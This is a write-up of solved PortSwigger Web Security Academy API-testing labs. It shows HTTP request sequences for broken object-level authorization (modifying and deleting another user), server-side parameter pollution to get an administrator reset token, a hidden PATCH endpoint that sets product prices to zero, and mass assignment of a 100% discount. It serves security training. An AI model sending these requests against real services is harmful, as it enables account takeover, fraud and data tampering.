# API Testing - PortSwigger Web Security Academy

![API Testing](images/overview/api-testing.png)

﷽

## Concept

API testing probes application API endpoints for security flaws. APIs expose direct access to business logic and data, expanding attack surface beyond HTML forms. Common flaws: broken object-level authorization (IDOR), mass assignment, parameter pollution, excessive data exposure, weak auth on hidden endpoints.

Process: endpoint discovery (JS files, docs, sitemaps, proxy history) → probe each for broken access control, improper validation, unsafe object references.

---

<details>
<summary>1. Exploiting an API endpoint using documentation</summary>

**Screenshots:**

![Baseline my-account wiener](images/01-exploiting-an-api-endpoint-using-documentation/01-baseline-my-account-wiener.png)
![PATCH /api/user/wiener](images/01-exploiting-an-api-endpoint-using-documentation/02-patch-api-user-wiener.png)
![GET /api 302 redirect](images/01-exploiting-an-api-endpoint-using-documentation/03-get-api-302-redirect.png)
![API documentation endpoints](images/01-exploiting-an-api-endpoint-using-documentation/04-api-documentation-endpoints.png)
![PATCH /api/user/carlos](images/01-exploiting-an-api-endpoint-using-documentation/05-patch-api-user-carlos-change-email.png)
![GET /api/user/carlos verify](images/01-exploiting-an-api-endpoint-using-documentation/06-get-api-user-carlos-verify.png)
![DELETE /api/user/carlos](images/01-exploiting-an-api-endpoint-using-documentation/07-delete-api-user-carlos.png)

Lab exposes REST API documented at `/api`. Three endpoints with **no authorization checks**:

| Method | Endpoint | Description |
|--------|----------|-------------|
| GET | `/user/{username}` | Returns user object |
| PATCH | `/user/{username}` | Updates email via `{"email": String}` |
| DELETE | `/user/{username}` | Deletes user |

Any authenticated user can modify/delete another user by changing the `username` path parameter.

**Payloads:**

```http
# Discover API docs
GET /api/ HTTP/2
Host: <target>.web-security-academy.net
Cookie: session=<wiener-session>

# PATCH own account (wiener) - works
PATCH /api/user/wiener HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"email":"wiener@burpsuite.com"}

# Exploit: PATCH carlos's email - broken object-level authorization
PATCH /api/user/carlos HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"email":"wiener@burpsuite.com"}

# Verify
GET /api/user/carlos HTTP/2
Cookie: session=<wiener-session>

# Delete carlos
DELETE /api/user/carlos HTTP/2
Cookie: session=<wiener-session>
```

Root cause: API trusts `username` path parameter without verifying session ownership. Classic IDOR on API endpoint.

</details>

---

<details>
<summary>2. Exploiting server-side parameter pollution in a query string</summary>

**Screenshots:**

![Lab landing page](images/02-server-side-parameter-pollution-in-query-strings/01-lab-landing-page.png)
![Burp proxy history - forgot password](images/02-server-side-parameter-pollution-in-query-strings/02-burp-proxy-history-forgot-password.png)
![Burp proxy history detail](images/02-server-side-parameter-pollution-in-query-strings/03-burp-proxy-history-detail.png)
![Repeater original forgot password](images/02-server-side-parameter-pollution-in-query-strings/04-repeater-original-forgot-password.png)
![Test duplicate username param](images/02-server-side-parameter-pollution-in-query-strings/05-test-duplicate-username-param.png)
![Duplicate param response](images/02-server-side-parameter-pollution-in-query-strings/06-duplicate-param-response.png)
![Intruder attack setup](images/02-server-side-parameter-pollution-in-query-strings/07-intruder-attack-setup.png)
![Intruder payload positions - username](images/02-server-side-parameter-pollution-in-query-strings/08-intruder-payload-positions-username.png)
![Intruder results - reset tokens](images/02-server-side-parameter-pollution-in-query-strings/09-intruder-results-reset-tokens.png)
![Reset token access](images/02-server-side-parameter-pollution-in-query-strings/10-reset-token-access.png)
![Administrator login page](images/02-server-side-parameter-pollution-in-query-strings/11-administrator-login-page.png)
![Admin panel delete carlos](images/02-server-side-parameter-pollution-in-query-strings/12-admin-panel-delete-carlos.png)
![Admin panel carlos delete](images/02-server-side-parameter-pollution-in-query-strings/13-admin-panel-carlos-delete.png)
![User deleted confirmation](images/02-server-side-parameter-pollution-in-query-strings/14-user-deleted-confirmation.png)

SSPP in **forgot-password** endpoint. Server processes duplicate `username` parameters, generating reset token for administrator.

**Payloads:**

```http
# Original request
POST /forgot-password HTTP/2
Cookie: session=<session>
Content-Type: application/x-www-form-urlencoded
csrf=<token>&username=wiener

# Parameter pollution - duplicate username
POST /forgot-password HTTP/2
Cookie: session=<session>
Content-Type: application/x-www-form-urlencoded
csrf=<token>&username=wiener&username=administrator

# Server generates reset token for administrator
# Use Intruder to extract token from responses, then:
GET /forgot-password?reset_token=<extracted-token> HTTP/2
Host: <target>.web-security-academy.net

# Login as administrator → admin panel → delete carlos
```

Root cause: Server concatenates/processes duplicate `username` values without validation.

</details>

---

<details>
<summary>3. Finding and exploiting an unused API endpoint</summary>

**Screenshots:**

![Baseline login page](images/03-finding-and-exploiting-an-unused-api-endpoint/01-baseline-login-page.png)
![Wiener account page](images/03-finding-and-exploiting-an-unused-api-endpoint/02-wiener-account.png)
![GET /cart request](images/03-finding-and-exploiting-an-unused-api-endpoint/03-get-cart-request.png)
![PATCH /cart request](images/03-finding-and-exploiting-an-unused-api-endpoint/04-patch-cart-request.png)
![POST /cart request](images/03-finding-and-exploiting-an-unused-api-endpoint/05-post-cart-request.png)
![Product page i33t jacket](images/03-finding-and-exploiting-an-unused-api-endpoint/06-product-page-i33t-jacket.png)
![Product description i33t jacket](images/03-finding-and-exploiting-an-unused-api-endpoint/15-product-description-i33t.png)
![Cart jacket total 267400](images/03-finding-and-exploiting-an-unused-api-endpoint/07-cart-jacket-total-267400.png)
![Cart not enough credit HTTP history](images/03-finding-and-exploiting-an-unused-api-endpoint/16-cart-not-enough-credit-http-history.png)
![Cart total 268737](images/03-finding-and-exploiting-an-unused-api-endpoint/17-cart-total-268737.png)
![HTTP history api products price](images/03-finding-and-exploiting-an-unused-api-endpoint/08-http-history-api-products-price.png)
![GET /api/products/1/price](images/03-finding-and-exploiting-an-unused-api-endpoint/09-get-api-products-1-price.png)
![PATCH /api/products/1/price](images/03-finding-and-exploiting-an-unused-api-endpoint/10-patch-api-products-1-price.png)
![PATCH body](images/03-finding-and-exploiting-an-unused-api-endpoint/11-patch-api-products-1-price-body.png)
![Price changed 0.01](images/03-finding-and-exploiting-an-unused-api-endpoint/12-price-changed-0-01.png)
![Price zero quantity 201](images/03-finding-and-exploiting-an-unused-api-endpoint/13-price-zero-quantity-201.png)
![Price update response](images/03-finding-and-exploiting-an-unused-api-endpoint/18-price-update-response.png)
![Checkout total response](images/03-finding-and-exploiting-an-unused-api-endpoint/19-checkout-total.png)
![Insufficient credit response](images/03-finding-and-exploiting-an-unused-api-endpoint/20-credit-checkout-response.png)
![Lab response page](images/03-finding-and-exploiting-an-unused-api-endpoint/14-response-page.png)

Hidden API endpoint `/api/products/1/price` discovered in proxy history. Accepts `PATCH` to modify price with no auth check.

**Payloads:**

```http
# Discover unused endpoint in proxy history
GET /api/products/1/price HTTP/2
Cookie: session=<wiener-session>
# Response: 200 OK, {"price":1337}

# Modify price to 0
PATCH /api/products/1/price HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"price":0}

# Verify
GET /api/products/1/price HTTP/2
Cookie: session=<wiener-session>
# Response: {"price":0}

# Add to cart - now free, place order
POST /cart HTTP/2
Cookie: session=<wiener-session>
```

Root cause: Unused endpoint left accessible, accepts state-changing `PATCH` without authorization.

</details>

---

<details>
<summary>4. Exploiting a mass assignment vulnerability</summary>

**Screenshots:**

![Baseline my-account wiener](images/04-mass-assignment-vulnerabilities/01-baseline-my-account-wiener.png)
![Shop page products](images/04-mass-assignment-vulnerabilities/02-shop-page-products.png)
![Empty cart](images/04-mass-assignment-vulnerabilities/03-empty-cart.png)
![Product page i33t jacket](images/04-mass-assignment-vulnerabilities/04-product-page-i33t-jacket.png)
![HTTP history api checkout](images/04-mass-assignment-vulnerabilities/05-http-history-api-checkout.png)
![POST api checkout chosen products](images/04-mass-assignment-vulnerabilities/06-post-api-checkout-chosen-products.png)
![POST api checkout full request](images/04-mass-assignment-vulnerabilities/07-post-api-checkout-full-request.png)
![PATCH api checkout 405](images/04-mass-assignment-vulnerabilities/08-patch-api-checkout-405.png)
![GET api checkout](images/04-mass-assignment-vulnerabilities/09-get-api-checkout.png)
![POST api checkout discount 100](images/04-mass-assignment-vulnerabilities/10-post-api-checkout-discount-100.png)
![POST api checkout discount 1000 400](images/04-mass-assignment-vulnerabilities/11-post-api-checkout-discount-1000-400.png)
![Intercept checkout query params](images/04-mass-assignment-vulnerabilities/12-intercept-checkout-query-params.png)
![GET order confirmation](images/04-mass-assignment-vulnerabilities/13-get-order-confirmation.png)
![Order confirmation total zero](images/04-mass-assignment-vulnerabilities/14-order-confirmation-total-zero.png)

`POST /api/checkout` accepts arbitrary `chosen_discount.percentage` field. Server mass-assigns without whitelist.

**Payloads:**

```http
# Normal checkout
POST /api/checkout HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"chosen_products":[{"product_id":"1","quantity":1}]}
# Response: 201 Created, order created

# Mass assignment - inject discount field
POST /api/checkout HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}
# Response: 201 Created, total $0.00

# Validation boundary test
POST /api/checkout HTTP/2
Cookie: session=<wiener-session>
Content-Type: application/json
{"chosen_discount":{"percentage":1000},"chosen_products":[{"product_id":"1","quantity":1}]}
# Response: 400 Bad Request, "Invalid percentage discount: 1000"

# Confirm free order
GET /cart/order-confirmation?order-confirmed=true HTTP/2
Cookie: session=<wiener-session>
```

Root cause: Server mass-assigns unvalidated JSON fields into order object. No property whitelist.

</details>

---

<details>
<summary>5. Exploiting server-side parameter pollution in a REST URL</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>